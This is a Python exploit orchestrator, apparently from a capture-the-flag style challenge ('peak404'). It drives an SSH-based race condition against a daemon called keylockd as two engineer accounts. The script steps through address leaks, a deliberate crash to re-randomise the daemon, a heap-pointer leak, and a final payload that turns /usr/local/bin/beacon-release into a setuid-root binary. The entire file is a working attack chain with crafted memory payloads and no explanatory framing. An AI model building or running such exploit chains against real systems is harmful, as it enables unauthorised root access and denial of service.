#!/usr/bin/env python3
"""Orchestrator for the keylockd BOTH-gap exploit.

Runs /tmp/klrace_helper.py on the target as engineer-red (port 2201) and
engineer-blue (port 2202), coordinates the race via /tmp/klrace files, and
steps through leak1 -> leak2 -> heap -> final while persisting state in
/tmp/peak404/orch_state.json.

Usage:
  race_orch.py setup
  race_orch.py both
  race_orch.py leak1
  race_orch.py leak1confirm
  race_orch.py leak2
  race_orch.py reroll
  race_orch.py heap
  race_orch.py final
  race_orch.py verify
  race_orch.py state
"""
import base64
import json
import os
import re
import shlex
import struct
import sys
import threading
import time

import paramiko

HOST = '<target-ip>'  # set to the target's address
CREDS = {
    'red': ('engineer-red', 2201, '/tmp/peak404/eng_red_key'),
    'blue': ('engineer-blue', 2202, '/tmp/peak404/blue_eng_key'),
}
LOCAL_HELPER = '/tmp/peak404/klrace_helper.py'
REMOTE_HELPER = '/tmp/klrace_helper.py'
RUNDIR = '/tmp/klrace'
STATE_PATH = '/tmp/peak404/orch_state.json'
LOG_PATH = '/tmp/peak404/race_orch_log.jsonl'

# Exact prefix emitted by keylockd dprintf (em dash is UTF-8 e2 80 94).
PREFIX = b"BOTH KEYS TURNED \xe2\x80\x94 release policy '"
SUFFIX = b"' applied to "
MODE_RE = re.compile(rb"\(mode ([0-7]+)\)")

STANDARD_REPLY = (b"release policy 'standard' applied to "
                  b"/usr/local/bin/beacon-release (mode 0755)")
FINAL_REPLY = (b"release policy 'standard' applied to "
               b"/usr/local/bin/beacon-release (mode 4755)")


def connect(side):
    user, port, keyfile = CREDS[side]
    c = paramiko.SSHClient()
    c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    c.connect(HOST, port=port, username=user, key_filename=keyfile,
              timeout=15, allow_agent=False, look_for_keys=False,
              banner_timeout=15)
    return c


def exec_cmd(client, cmd, timeout=30):
    stdin, stdout, stderr = client.exec_command(cmd, timeout=timeout)
    out = stdout.read()
    err = stderr.read()
    rc = stdout.channel.recv_exit_status()
    return rc, out.decode(errors='replace'), err.decode(errors='replace')


def red_cmd(cmd, timeout=30):
    c = connect('red')
    try:
        return exec_cmd(c, cmd, timeout)
    finally:
        c.close()


def load_state():
    try:
        with open(STATE_PATH) as f:
            return json.load(f)
    except Exception:
        return {}


def save_state(st):
    tmp = STATE_PATH + '.tmp'
    with open(tmp, 'w') as f:
        json.dump(st, f, indent=2, sort_keys=True)
    os.replace(tmp, STATE_PATH)


def clean_rundir():
    rc, out, err = red_cmd(
        'rm -f /tmp/klrace/blue_ready /tmp/klrace/t0 /tmp/klrace/blue_result.json')
    if rc != 0:
        print('  WARN clean rc=%s err=%r' % (rc, err[:200]))
    time.sleep(0.05)


def log_attempt(stage, attempt, res, extra=None):
    rec = {'ts': time.time(), 'stage': stage, 'attempt': attempt,
           'extra': extra or {}}
    for side in ('red', 'blue'):
        r = res.get(side, {})
        rec[side] = {'rc': r.get('rc'), 'err': r.get('err', '')[:1500],
                     'out': r.get('out', '')[:5000]}
    try:
        with open(LOG_PATH, 'a') as f:
            f.write(json.dumps(rec) + '\n')
    except Exception as e:
        print('  WARN log write failed: %r' % (e,))


def extract_json(out):
    for line in reversed(out.splitlines()):
        line = line.strip()
        if line.startswith('{') and line.endswith('}'):
            try:
                return json.loads(line)
            except Exception:
                continue
    return None


def decode_result(js):
    """Decode the helper's *_b64 fields into bytes under short names."""
    if not isinstance(js, dict):
        return js
    out = dict(js)
    for k in list(js.keys()):
        if k.endswith('_b64') and isinstance(js[k], str):
            try:
                out[k[:-4]] = base64.b64decode(js[k])
            except Exception:
                pass
    return out


def run_pair(red_args, blue_args, timeout=30):
    """Open both SSH clients first, then run both helpers concurrently."""
    cr = connect('red')
    try:
        cb = connect('blue')
    except Exception:
        try:
            cr.close()
        except Exception:
            pass
        raise
    cmds = {
        'red': 'python3 %s red %s' % (
            REMOTE_HELPER, ' '.join(shlex.quote(str(a)) for a in red_args)),
        'blue': 'python3 %s blue %s' % (
            REMOTE_HELPER, ' '.join(shlex.quote(str(a)) for a in blue_args)),
    }
    res = {}

    def worker(side, client):
        try:
            rc, out, err = exec_cmd(client, cmds[side], timeout=timeout + 15)
            res[side] = {'rc': rc, 'out': out, 'err': err}
        except Exception as e:
            res[side] = {'rc': -1, 'out': '', 'err': repr(e)}

    threads = [threading.Thread(target=worker, args=('red', cr)),
               threading.Thread(target=worker, args=('blue', cb))]
    for t in threads:
        t.start()
    for t in threads:
        t.join(timeout + 20)
    for c in (cr, cb):
        try:
            c.close()
        except Exception:
            pass
    for side in ('red', 'blue'):
        r = res.setdefault(side, {'rc': -1, 'out': '', 'err': 'no result'})
        r['json'] = decode_result(extract_json(r.get('out', '')))
    return res


def show(name, val):
    if val is None:
        print('  %-12s (none)' % name)
    elif isinstance(val, (bytes, bytearray)):
        print('  %-12s %r' % (name, bytes(val)[:400]))
    else:
        print('  %-12s %r' % (name, val))


def show_res(res, fields=('turn', 'ctrl')):
    for side in ('red', 'blue'):
        r = res.get(side, {})
        js = r.get('json') or {}
        for f in fields:
            if f in js:
                show('%s.%s' % (side, f), js[f])
        if r.get('err'):
            show('%s.stderr' % side, r['err'][:300])


def get_pid():
    try:
        rc, out, err = red_cmd('pidof keylockd || pgrep -x keylockd')
    except Exception:
        return None
    out = out.strip()
    if not out:
        return None
    try:
        return int(out.split()[0])
    except ValueError:
        return None


def do_setup():
    """Upload the helper to both engineers and prepare /tmp/klrace."""
    with open(LOCAL_HELPER, 'rb') as f:
        data = f.read()
    b64 = base64.b64encode(data).decode()
    ok = True
    for side in ('red', 'blue'):
        try:
            c = connect(side)
        except Exception as e:
            print('  connect %s failed: %r' % (side, e))
            ok = False
            continue
        try:
            cmd = ('printf %%s %s | base64 -d > %s && chmod 755 %s && '
                   'python3 -m py_compile %s && echo HELPER_OK'
                   % (shlex.quote(b64), REMOTE_HELPER, REMOTE_HELPER,
                      REMOTE_HELPER))
            rc, out, err = exec_cmd(c, cmd, timeout=20)
            print('  %s helper upload rc=%s out=%r err=%r'
                  % (side, rc, out.strip()[:80], err.strip()[:200]))
            if 'HELPER_OK' not in out:
                ok = False
        finally:
            c.close()

    rc, out, err = red_cmd('mkdir -p %s && chmod 777 %s && ls -ld %s'
                           % (RUNDIR, RUNDIR, RUNDIR))
    print('  rundir: %s' % out.strip())
    if rc != 0:
        print('  WARN rundir rc=%s err=%r' % (rc, err[:200]))
        ok = False

    c = connect('blue')
    try:
        rc, out, err = exec_cmd(
            c, 'touch %s/.probe_blue && rm -f %s/.probe_blue && echo WRITE_OK'
               % (RUNDIR, RUNDIR), timeout=15)
        print('  blue write probe rc=%s out=%r' % (rc, out.strip()))
        if 'WRITE_OK' not in out:
            ok = False
    finally:
        c.close()

    pid = get_pid()
    st = load_state()
    st['pid'] = pid
    save_state(st)
    print('  keylockd pid=%r' % pid)
    print('setup %s' % ('OK' if ok else 'FAILED'))
    return 0 if ok else 2


def do_both():
    """Sanity race: both TURN 2 ms apart, no abort."""
    clean_rundir()
    res = run_pair(['both'], ['both'])
    log_attempt('both', 1, res)
    rt = (res['red']['json'] or {}).get('turn')
    bt = (res['blue']['json'] or {}).get('turn')
    print('both sanity race')
    show_res(res, fields=('turn',))
    seen = (rt or b'') + (bt or b'')
    if b'BOTH KEYS TURNED' in seen:
        print('  both sanity OK')
        return 0
    print('  both sanity FAILED')
    return 2


def do_leak1(confirm=False, max_attempts=8):
    st = load_state()
    prev = st.get('base_low32') if confirm else None
    if not confirm:
        st.pop('base_low32', None)
        st.pop('base', None)
    p = bytearray(49)
    p[8:12] = b'BOTH'
    p[48] = 0xE8
    for attempt in range(1, max_attempts + 1):
        clean_rundir()
        res = run_pair(['leak', p.hex()], ['leak'])
        log_attempt('leak1_confirm' if confirm else 'leak1', attempt, res)
        rt = (res['red']['json'] or {}).get('turn')
        bt = (res['blue']['json'] or {}).get('turn')
        print('leak1%s attempt %d' % ('-confirm' if confirm else '', attempt))
        show_res(res, fields=('turn', 'ctrl'))
        ok_red = rt is not None and STANDARD_REPLY in rt
        ok_blue = (bt is not None and
                   b"release policy '(null)' applied to RED (mode " in bt)
        m = MODE_RE.search(bt) if bt else None
        if ok_red and ok_blue and m:
            mode = int(m.group(1), 8)
            blo = (mode - 0x4169) & 0xFFFFFFFF
            print('  mode=%o -> base_low32=0x%08x aligned=%s'
                  % (mode, blo, (blo & 0xFFF) == 0))
            if (blo & 0xFFF) != 0 or blo == 0:
                print('  invalid base alignment; retrying')
                time.sleep(3.5)
                continue
            if confirm and prev is not None and blo != prev:
                print('  MISMATCH saved=0x%08x seen=0x%08x' % (prev, blo))
                return 3
            st['base_low32'] = blo
            if not confirm:
                st.pop('base', None)
            save_state(st)
            print('leak1 OK base_low32=0x%08x' % blo)
            return 0
        print('  race not successful; waiting out possible 3s lockout')
        time.sleep(3.5)
    return 2


def do_leak2(max_attempts=8):
    st = load_state()
    blo = st.get('base_low32')
    if blo is None:
        print('no base_low32 in state; run leak1 first')
        return 4
    c0 = (blo + 0x5BE0) >> 32
    c1 = (blo + 0x6008) >> 32
    if c0 != c1:
        print('carry mismatch between 0x5be0 and 0x6008 (base_low32=0x%08x); '
              'use reroll first' % blo)
        return 3
    target = (blo + 0x6008) & 0xFFFFFFFF
    p = bytearray(52)
    p[8:12] = b'BOTH'
    p[48:52] = struct.pack('<I', target)
    for attempt in range(1, max_attempts + 1):
        clean_rundir()
        res = run_pair(['leak', p.hex()], ['leak'])
        log_attempt('leak2', attempt, res)
        rt = (res['red']['json'] or {}).get('turn')
        bt = (res['blue']['json'] or {}).get('turn')
        print('leak2 attempt %d' % attempt)
        show_res(res, fields=('turn', 'ctrl'))
        ok_red = rt is not None and STANDARD_REPLY in rt
        if bt is None:
            print('  no blue reply; retrying')
            time.sleep(3.5)
            continue
        idx = bt.find(PREFIX)
        if idx < 0:
            print('  blue had no BOTH reply; retrying')
            time.sleep(3.5)
            continue
        rest = bt[idx + len(PREFIX):]
        j = rest.find(SUFFIX)
        if j < 0:
            print('  parse error: suffix missing; rest=%r' % rest[:200])
            time.sleep(3.5)
            continue
        raw = rest[:j]
        print('  raw name (%d bytes): %s' % (len(raw), raw.hex()))
        if len(raw) == 6:
            val = int.from_bytes(raw + b'\x00\x00', 'little')
            base = val - 0x6008
            print('  candidate base=0x%x low32=0x%08x'
                  % (base, base & 0xFFFFFFFF))
            if (base & 0xFFF) != 0 or (base & 0xFFFFFFFF) != blo or base <= 0:
                print('  validation failed (base_low32 expected 0x%08x)' % blo)
                time.sleep(3.5)
                continue
            if not ok_red:
                print('  red side not standard; retrying')
                time.sleep(3.5)
                continue
            st['base'] = base
            save_state(st)
            print('leak2 OK base=0x%x' % base)
            return 0
        if raw and raw[0] == 0x08:
            print('  TRUNCATED self-pointer (byte0=0x08); REROLL REQUIRED')
            return 3
        print('  unexpected name (not our shifted policy); retrying')
        time.sleep(3.5)
    return 2


def do_reroll(max_attempts=5):
    st = load_state()
    blo = st.get('base_low32')
    if blo is None:
        print('no base_low32 in state; run leak1 first')
        return 4
    c0 = (blo + 0x5BE0) >> 32
    c1 = (blo + 0x5C58) >> 32
    if c0 != c1:
        print('carry mismatch for crash target 0x5c58; cannot crash this base')
        return 3
    old = get_pid()
    print('old keylockd pid=%r' % old)
    target = (blo + 0x5C58) & 0xFFFFFFFF
    p = bytearray(52)
    p[8:12] = b'BOTH'
    p[48:52] = struct.pack('<I', target)
    for attempt in range(1, max_attempts + 1):
        clean_rundir()
        res = run_pair(['leak', p.hex()], ['leak'])
        log_attempt('crash', attempt, res)
        print('reroll attempt %d' % attempt)
        show_res(res, fields=('turn', 'ctrl'))
        new = old
        for _ in range(10):
            time.sleep(0.5)
            new = get_pid()
            if new and new != old:
                break
        print('  keylockd pid now=%r' % new)
        if new and new != old:
            print('  daemon crashed and restarted; waiting for listen')
            time.sleep(0.8)
            st.pop('base_low32', None)
            st.pop('base', None)
            st['pid'] = new
            save_state(st)
            print('  state cleared; rerun leak1')
            return 0
        print('  no restart detected; waiting out lockout')
        time.sleep(3.5)
    return 2


def do_heap(max_attempts=6):
    st = load_state()
    blo = st.get('base_low32')
    base = st.get('base')
    if blo is None or base is None:
        print('need base_low32 and base in state; run leak1 and leak2 first')
        return 4
    if ((blo + 0x5BE0) >> 32) != ((blo + 0x60C0) >> 32):
        print('carry mismatch for 0x60c0; reroll needed')
        return 3
    target = (blo + 0x60C0) & 0xFFFFFFFF
    p = bytearray(52)
    p[8:12] = b'BOTH'
    p[48:52] = struct.pack('<I', target)
    for attempt in range(1, max_attempts + 1):
        clean_rundir()
        res = run_pair(['heap', p.hex(), hex(base), hex(blo)], ['heap'])
        log_attempt('heap', attempt, res)
        ro = res['red'].get('json')
        bo = res['blue'].get('json')
        rt = ro.get('turn') if ro else None
        bt = bo.get('turn') if bo else None
        print('heap attempt %d' % attempt)
        show('red.turn', rt)
        show('blue.turn', bt)
        show('red.ctrl', (ro or {}).get('ctrl'))
        if ro:
            print('    red.ok=%r r_low32=%r r_full=%r delta=%r why=%r'
                  % (ro.get('ok'), ro.get('r_low32_hex'),
                     ro.get('r_full_hex'), ro.get('delta_hex'), ro.get('why')))
            if 'note' in ro:
                show('red.note', ro['note'])
        if res['red'].get('err'):
            show('red.stderr', res['red']['err'][:300])
        if res['blue'].get('err'):
            show('blue.stderr', res['blue']['err'][:300])
        if ro and ro.get('ok') is True:
            r_low = int(ro['r_low32_hex'], 16)
            r_full = int(ro['r_full_hex'], 16)
            note = ro.get('note', b'')
            print('  heap leak OK r_low32=0x%08x r_full=0x%x delta=0x%x'
                  % (r_low, r_full, r_full - base))
            if b'NOTE stored (32 bytes)' not in note:
                print('  WARNING: fake-policy NOTE reply not confirmed: %r'
                      % (note[:200],))
            st['r_low32'] = r_low
            st['r_full'] = r_full
            save_state(st)
            return 0
        print('  heap stage not successful; waiting out lockout')
        time.sleep(3.5)
    return 2


def do_final(max_attempts=6):
    st = load_state()
    r_full = st.get('r_full')
    if r_full is None:
        print('no r_full in state; run heap first')
        return 4
    p = bytearray(56)
    p[8:12] = b'BOTH'
    p[48:56] = struct.pack('<Q', r_full)
    for attempt in range(1, max_attempts + 1):
        clean_rundir()
        res = run_pair(['final'], ['final', p.hex()])
        log_attempt('final', attempt, res)
        ro = res['red'].get('json')
        bo = res['blue'].get('json')
        rt = ro.get('turn') if ro else None
        rctrl = ro.get('ctrl') if ro else None
        bt = bo.get('turn') if bo else None
        bctrl = bo.get('ctrl') if bo else None
        print('final attempt %d' % attempt)
        show('red.turn', rt)
        show('red.ctrl', rctrl)
        show('blue.turn', bt)
        show('blue.ctrl', bctrl)
        if res['red'].get('err'):
            show('red.stderr', res['red']['err'][:300])
        if res['blue'].get('err'):
            show('blue.stderr', res['blue']['err'][:300])
        if rt is not None and FINAL_REPLY in rt:
            print('  FINAL RACE SUCCESS')
            st['final_ok'] = True
            save_state(st)
            return 0
        print('  final race not successful; waiting out lockout')
        time.sleep(3.5)
    return 2


def do_verify():
    cmd = ('ls -l /usr/local/bin/beacon-release; '
           'ls -la /run/peak404-progress 2>&1; '
           'cat /run/peak404-progress/summit 2>&1; '
           'pgrep -a keylockd')
    rc, out, err = red_cmd(cmd)
    print('verify rc=%s' % rc)
    print(out, end='')
    if err:
        print('stderr:', err)
    return 0 if '-rwsr-xr-x' in out and 'root' in out else 2


def do_state():
    st = load_state()
    out = {}
    for k, v in st.items():
        if isinstance(v, int) and k in ('base', 'base_low32', 'r_low32', 'r_full'):
            out[k] = hex(v)
        else:
            out[k] = v
    print(json.dumps(out, indent=2, sort_keys=True))
    return 0


def main():
    if len(sys.argv) < 2:
        print(__doc__)
        return 1
    cmd = sys.argv[1]
    if cmd == 'setup':
        return do_setup()
    if cmd == 'both':
        return do_both()
    if cmd == 'leak1':
        return do_leak1(False)
    if cmd == 'leak1confirm':
        return do_leak1(True)
    if cmd == 'leak2':
        return do_leak2()
    if cmd == 'reroll':
        return do_reroll()
    if cmd == 'heap':
        return do_heap()
    if cmd == 'final':
        return do_final()
    if cmd == 'verify':
        return do_verify()
    if cmd == 'state':
        return do_state()
    print('unknown command %r' % cmd)
    return 1


if __name__ == '__main__':
    sys.exit(main())
